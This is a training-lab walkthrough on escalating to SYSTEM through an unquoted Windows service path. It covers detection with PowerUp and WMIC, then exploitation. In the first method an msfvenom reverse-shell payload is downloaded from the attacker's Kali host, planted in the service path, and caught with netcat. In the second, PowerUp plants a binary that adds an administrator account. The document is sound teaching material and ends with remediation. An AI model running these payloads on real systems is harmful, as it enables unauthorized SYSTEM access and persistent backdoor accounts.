## **INTRODUCTION**

Unquoted service paths represent a frequent misconfiguration in Windows environments where service executables containing spaces in their file paths are not enclosed in quotes. For security professionals, identifying these vulnerabilities is crucial as they facilitate privilege escalation from a standard user to LocalSystem. This module covers the detection of these paths using PowerUp and manual WMI queries, followed by exploitation techniques involving binary planting and service manipulation to achieve elevated access.

## **Understanding the Vulnerability**

Windows services parse file paths sequentially when quotation marks are absent. This behavior stems from backward compatibility but introduces security risks when write permissions exist on parent directories. If a service path is unquoted, the system ambiguously attempts to execute files in a hierarchical order before finding the correct target.

> |   |   |
> |---|---|
> ||**Key Point: Execution Order**|
> 
> For a path like `C:\Program Files\Some Service\service.exe`, Windows will first look for `C:\Program.exe`, then `C:\Program Files\Some.exe`. If an attacker can write to these locations, the service runs the malicious file instead.

## LAB ACCESS GUIDELINES

To support the completion of this scenario, you are provided with a Kali VM for receiving reverse connections and a target Windows machine.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.100|rangeadmin|password_CR1|
|Windows|192.168.125.200|Darvin|password_DR1|

For VPN access steps see the Rules section.

## **Service Enumeration**

The first step in capitalizing on this vulnerability is identifying running services that lack proper path quoting. We will begin by accessing the Windows machine.

Open PowerShell and confirm your current low-privileged access:

```
whoami /all
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/01170f92_whoamiall.png)

Navigate to the tools directory to utilize the **PowerUp** script, which automates the detection of privilege escalation vectors.

```
cd C:\Users\Darvin\Desktop\PrivEscTool
Import-Module .\PowerUP.ps1
Get-UnquotedService
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/450afbcb_enumerateauto.png)

The output identifies **Hanas Service** as vulnerable to the Unquoted Service Path. We will now explore two methods to exploit this: manual binary planting and automated exploitation.

## **Manual Verification and Analysis**

Automated tools provide a baseline, but manual verification ensures the specific service allows for binary hijacking and helps verify file system permissions.

Open `cmd` and execute the following WMIC command to filter for unquoted paths excluding Windows system files:

```
wmic service get name,displayname,startmode,pathname | findstr /i /v "C:\Windows\\" |findstr /i /v """
```

> |   |   |
> |---|---|
> ||**Reflection Point:** Why do we specifically filter out results containing "C:\Windows"?|

_Model Answer: Services located in "C:\Windows" are typically core operating system files. These directories are generally protected by default permissions, making them less likely to be vulnerable to user-level write attacks, and thus are excluded to reduce noise in the results._

Query the specific service details:

```
sc qc "Hanas Service"
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/abbaf04f_manuallyenumerate.png)

The output confirms the service runs as **LocalSystem**. Next, verify if the current user has write permissions in the directory path using `icacls`.

```
icacls "C:\Program Files\hanas service"
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/7a64c841_permissions.png)

> |   |   |
> |---|---|
> ||**Easy to Confuse: Unquoted Path vs. Weak Folder Permissions**|
> 
> It is easy to confuse these two vulnerabilities. Unquoted Service Paths rely on Windows misinterpreting the _path_ string due to spaces. Weak Folder Permissions refer to the ability to overwrite the service executable itself. While this exploit requires weak permissions in the parent folder to plant a _new_ binary (like `Program.exe`), it does not necessarily mean the original service binary itself is writable.

## **Exploitation Method 1: Manual Binary Planting**

With the vulnerability confirmed, we will generate a reverse shell payload and plant it in the intercepted path to gain SYSTEM privileges.

On the **Kali** machine, generate a malicious executable:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > payload.exe
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/9a0d0d2b_createvirusandhost.png)

Host the payload using a Python HTTP server:

```
python -m http.server
```

Return to the **Windows** machine (PowerShell) and download the payload to the vulnerable path, renaming it to intercept the service call:

```
iwr -Uri http://192.168.125.100:8000/payload.exe -Outfile "C:\Program Files\hanas service\Service.exe"
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/6faee438_transfer.png)

> |   |   |
> |---|---|
> ||**Watch out for this: Listener Configuration**|
> 
> Ensure your Netcat listener is running _before_ you restart the service on Windows. If the service attempts to connect and the listener is closed, the execution will fail, and the service may enter a hung state, requiring a machine reboot to reset.

Setup a listener on **Kali**:

```
nc -nlvp 1234
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/2082e2b1_listener.png)

To trigger the exploit, restart the service on the Windows machine via `cmd`:

```
sc stop "Hanas Service"
sc start "Hanas Service"
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/3731bbf6_startservice.png)

Check your Kali listener. You should receive a connection.

```
whoami
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/8b6e1b0d_gotshell.png)

We have successfully achieved a shell as **nt authority\system**.

> |   |   |
> |---|---|
> ||**Reflection Point:** Why is the shell granted `nt authority\system` privileges?|

_Model Answer: The shell inherits the privileges of the process that executed it. Since the Hanas Service is configured to run as LocalSystem, and it executed our payload believing it was the valid service binary, our payload also runs with LocalSystem privileges._

## **Exploitation Method 2: Automated Manipulation**

While manual exploitation demonstrates the underlying mechanics, automated tools like PowerUp can streamline the process by creating service binaries that manipulate user groups.

Use PowerUp to automatically write a binary that adds a user to the local administrators group:

```
Write-ServiceBinary -Name 'Hanas Service' -Path 'C:\Program Files\hanas service\Service.exe'
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/cb5f2f37_abusefunction.png)

Restart the service to execute the new binary:

```
sc start "Hanas Service"
```

Verify the new administrator user creation:

```
net localgroup administrators
```

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/653f8c66_addjohntolocalgroup.png)

With the new administrative credentials (user: `john`, password: `Password123!`), verify access via RDP from Kali:

```
xfreerdp /u:john /p:'Password123!' /v:192.168.125.200
```

Accept the certificate. The Server Manager should open, confirming administrative access.

![](https://cdn.cyberranges.com/public/user/6654991e2fd877001bcaf014/586166ef_rdpfromkali.png)

**NOTE:** If RDP is not enabled on the target, you may need to enable it via registry keys or command line, though in this lab environment it is pre-configured.

## **CONCLUSION**

This scenario demonstrated the critical risk posed by unquoted service paths combined with weak file permissions. By leveraging tools like PowerUp and manual WMI queries, you identified a vulnerable service and exploited the Windows path parsing logic to escalate privileges to SYSTEM. Remediation involves ensuring all service paths containing spaces are enclosed in double quotes and strictly managing folder permissions to prevent unauthorized binary placement.